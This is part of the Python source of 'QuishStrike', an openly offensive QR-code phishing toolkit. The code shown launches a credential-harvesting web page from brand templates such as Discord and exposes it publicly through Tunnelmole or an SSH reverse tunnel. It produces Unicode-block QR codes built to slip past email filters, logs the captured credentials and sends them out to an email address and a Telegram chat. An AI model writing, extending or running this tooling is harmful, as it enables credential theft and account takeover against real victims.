    tm_exe = CONFIG["tunnel"].get("tmole_path", "tmole")
    if shutil.which(tm_exe):
        print(f"{B}[*] Starting Tunnelmole (no warning page)...{END}")
        try:
            proc = subprocess.Popen(
                [tm_exe, str(port)],
                stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                text=True, bufsize=1
            )
            url_re = re.compile(r"https://[a-zA-Z0-9\-]+\.tunnelmole\.(net|com|io)")
            public_url = _read_url_from_proc(proc, url_re, timeout=30)
            if public_url:
                return _register_tunnel(proc, public_url, "Tunnelmole")
            else:
                print(f"{Y}[!] Tunnelmole returned no URL within 30s.{END}")
                proc.terminate()
        except Exception as e:
            print(f"{R}[!] Tunnelmole failed: {e}{END}")

    # ── Priority 2: localhost.run ──────────────────────────────────────
    if shutil.which("ssh"):
        print(f"{B}[*] Starting localhost.run tunnel...{END}")
        try:
            proc = subprocess.Popen(
                ["ssh", "-R", f"80:localhost:{port}",
                 "-o", "StrictHostKeyChecking=accept-new",
                 "-o", "ServerAliveInterval=30",
                 "-o", "ExitOnForwardFailure=yes",
                 "-o", "BatchMode=yes",
                 "nokey@localhost.run"],
                stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                text=True, bufsize=1
            )
            url_re = re.compile(r"https://[a-zA-Z0-9\-]+\.lhr\.(life|rocks|link)")
            public_url = _read_url_from_proc(proc, url_re, timeout=30)
            if public_url:
                return _register_tunnel(proc, public_url, "localhost.run")
            else:
                print(f"{Y}[!] localhost.run returned no URL within 30s.{END}")
                proc.terminate()
        except Exception as e:
            print(f"{R}[!] localhost.run failed: {e}{END}")

    # ── Fallback: LAN IP ────────────────────────────────────────────────
    lan_ip = get_lan_ip()
    fallback_url = f"http://{lan_ip}:{port}"
    print(f"{Y}[!] All tunnels failed. Falling back to LAN-only URL: {fallback_url}{END}")
    print(f"{DIM}    Victim must be on the same Wi-Fi network.{END}")
    return fallback_url


# ── Interactive UI ─────────────────────────────────────────────────────────
BANNER = r"""
 ██████╗ ██╗   ██╗██╗███████╗██╗  ██╗███████╗████████╗██████╗ ██╗██╗  ██╗███████╗
██╔═══██╗██║   ██║██║██╔════╝██║  ██║██╔════╝╚══██╔══╝██╔══██╗██║██║ ██╔╝██╔════╝
██║   ██║██║   ██║██║███████╗███████║███████╗   ██║   ██████╔╝██║█████╔╝ █████╗  
██║▄▄ ██║██║   ██║██║╚════██║██╔══██║╚════██║   ██║   ██╔══██╗██║██╔═██╗ ██╔══╝  
╚██████╔╝╚██████╔╝██║███████║██║  ██║███████║   ██║   ██║  ██║██║██║  ██╗███████╗
 ╚══▀▀═╝  ╚═════╝ ╚═╝╚══════╝╚═╝  ╚═╝╚══════╝   ╚═╝   ╚═╝  ╚═╝╚═╝╚═╝  ╚═╝╚══════╝
"""

def print_banner():
    os.system("clear")
    print(f"{M}{BANNER}{END}")
    print(f"{C}        ◈ ASCII/Unicode QR Phishing Toolkit v1.3.0 ◈ PART OF TENSORGATE ◈{END}")
    print(f"{DIM}        Unicode-block evasion · real-IP leak · device FP · correlation{END}")
    print(f"{C}{'═' * 88}{END}\n")


def print_template_menu():
    print(f"{B}Available Templates:{END}")
    keys = list(TEMPLATE_REGISTRY.keys())
    for i, k in enumerate(keys, 1):
        meta = TEMPLATE_REGISTRY[k]
        star = " ⭐" if k == "discord" else ""
        print(f"  {Y}[{i:>2}]{END}  {meta['name']:<20}{star}")
    print(f"  {R}[ 0]{END}  Back\n")
    return keys


def interactive_mode():
    print_banner()
    keys = print_template_menu()
    try:
        choice = int(input(f"{B}>> Select template: {END}").strip())
    except (ValueError, EOFError):
        return
    if choice == 0 or not (1 <= choice <= len(keys)):
        return
    template = keys[choice - 1]
    meta = TEMPLATE_REGISTRY[template]

    print(f"\n{G}[+] Selected: {meta['name']}{END}")

    port = find_free_port(CONFIG["server"]["port"])
    if port != CONFIG["server"]["port"]:
        print(f"{Y}[i] Port {CONFIG['server']['port']} busy — using {port} instead.{END}")

    app = build_app(template, campaign_id=f"qs-{int(time.time())}")
    threading.Thread(
        target=lambda: app.run(host=CONFIG["server"]["host"], port=port,
                               debug=False, use_reloader=False),
        daemon=True
    ).start()
    time.sleep(1.5)

    public_url = start_tunnel(port)
    if not public_url:
        print(f"{R}[!] No public URL available. Aborting.{END}")
        return

    notify(f"🌊 *QuishStrike — Live*\n"
           f"Template: `{template}`\n"
           f"Public URL: `{public_url}`",
           "QuishStrike — Live", "rocket")

    print(f"\n{G}[+] Phishing page live at: {public_url}{END}")
    print(f"{DIM}    Credentials will be logged to {DB_PATH}{END}")
    print(f"{DIM}    Email → {CONFIG['exfil']['email']['to']}{END}")
    print(f"{DIM}    Telegram → chat {CONFIG['exfil']['telegram']['chat_id']}{END}\n")

    print(f"{B}── Deliverables ──{END}")
    ascii_qr = generate_ascii_qr(public_url)
    html_qr  = generate_html_qr(public_url)
    logo     = os.path.join(STATIC_DIR, "logo_discord.png") if template == "discord" else None
    png = generate_qr_image(public_url,
                            output=os.path.join(BASE_DIR, f"qr_{template}.png"),
                            logo_path=logo)

    with open(os.path.join(BASE_DIR, f"qr_{template}_ascii.txt"), "w") as f:
        f.write(ascii_qr)
    with open(os.path.join(BASE_DIR, f"qr_{template}_html.html"), "w") as f:
        f.write(html_qr)

    print(f"\n{Y}[ASCII QR — paste into email body]{END}\n")
    print(ascii_qr)
    print(f"\n{G}[+] Saved artefacts:{END}")
    print(f"    {B}qr_{template}_ascii.txt{END}   — Unicode-block QR")
    print(f"    {B}qr_{template}_html.html{END}   — HTML span QR")
    print(f"    {B}{png}{END}")

    print(f"\n{DIM}Press Ctrl+C to stop the server.{END}")
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print(f"\n{Y}[*] Shutting down...{END}")
    finally:
        _cleanup_tunnel()
        notify(f"🛑 *QuishStrike — Stopped*\nTemplate: `{template}`",
               "QuishStrike — Stopped", "zzz")


# ── CLI ────────────────────────────────────────────────────────────────────
def cli_mode(args):
    if args.list:
        print_banner()
        print_template_menu()
        return

    template = args.template
    if template not in TEMPLATE_REGISTRY:
        print(f"{R}[!] Unknown template: {template}{END}")
        print(f"{Y}[i] Use --list to see available templates.{END}")
        sys.exit(1)

    meta = TEMPLATE_REGISTRY[template]

    port = args.port or find_free_port(CONFIG["server"]["port"])
    if not args.port and port != CONFIG["server"]["port"]:
        print(f"{Y}[i] Port {CONFIG['server']['port']} busy — using {port} instead.{END}")

    app = build_app(template, campaign_id=f"qs-{int(time.time())}")
    threading.Thread(
        target=lambda: app.run(host=CONFIG["server"]["host"], port=port,
                               debug=False, use_reloader=False),
        daemon=True
    ).start()
    time.sleep(1.5)

    public_url = args.url or start_tunnel(port)
    if not public_url:
        print(f"{R}[!] Could not establish a public URL.{END}")
        sys.exit(1)

    notify(f"🌊 *QuishStrike — Live*\n"
           f"Template: `{template}`\n"
           f"Public URL: `{public_url}`",
           "QuishStrike — Live", "rocket")

    print(f"{G}[+] {meta['name']} phishing page: {public_url}{END}")
    if not any(t in public_url for t in ("tunnelmole", "lhr.life", "lhr.rocks",
                                          "lhr.link", "trycloudflare", "ngrok",
                                          "loclx", "serveo", "pinggy")):
        print(f"{Y}[i] No tunnel detected — using LAN IP. Victim must be on the same Wi-Fi.{END}")

    ascii_qr = generate_ascii_qr(public_url)
    html_qr  = generate_html_qr(public_url)
    logo     = os.path.join(STATIC_DIR, "logo_discord.png") if template == "discord" else None
    png = generate_qr_image(public_url,
                            output=os.path.join(BASE_DIR, f"qr_{template}.png"),
                            logo_path=logo)

    with open(os.path.join(BASE_DIR, f"qr_{template}_ascii.txt"), "w") as f:
        f.write(ascii_qr)
    with open(os.path.join(BASE_DIR, f"qr_{template}_html.html"), "w") as f:
        f.write(html_qr)

    if args.ascii_only:
        print(ascii_qr)
    else:
        print(f"\n{Y}[ASCII QR]{END}\n{ascii_qr}\n")
        print(f"{G}[+] Artefacts: qr_{template}_ascii.txt, qr_{template}_html.html, {png}{END}")

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print(f"\n{Y}[*] Stopped.{END}")
    finally:
        _cleanup_tunnel()
        notify(f"🛑 *QuishStrike — Stopped*\nTemplate: `{template}`",
               "QuishStrike — Stopped", "zzz")


def build_parser():
    p = argparse.ArgumentParser(
        prog="quishstrike",
        description="QuishStrike — ASCII/Unicode QR Phishing Toolkit"
    )
    p.add_argument("-t", "--template", help="Phishing template name (see --list)")
    p.add_argument("-l", "--list", action="store_true", help="List available templates")
    p.add_argument("-p", "--port", type=int, help="Local port (default 8080, auto-bumps if busy)")
    p.add_argument("-u", "--url", help="Public URL override (skip tunnel)")
    p.add_argument("--ascii-only", action="store_true", help="Only print ASCII QR")
    return p


# ── TensorGate handshake ─────────────────────────────────────────────────────
# This tool is a TensorGate component. It refuses to run on its own so that
# TensorGate remains the single entry point.
TOOL_NAME = "QuishStrike"
TENSORGATE_LAUNCH_ENV = "TENSORGATE_LAUNCHED"


def _require_tensorgate() -> bool:
    """Return True only when launched by TensorGate."""

    if os.environ.get(TENSORGATE_LAUNCH_ENV) != "1":
        print(
            f"[!] {TOOL_NAME} only runs under TensorGate. "
            f"Launch it from the TensorGate menu."
        )
        return False
    return True


def main():
    if not _require_tensorgate():
        return 1
    parser = build_parser()
    args = parser.parse_args()
    if args.list or not args.template:
        try:
            interactive_mode()
        except KeyboardInterrupt:
            print(f"\n{Y}[*] Bye.{END}")
    else:
        cli_mode(args)


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    finally:
        _cleanup_tunnel()
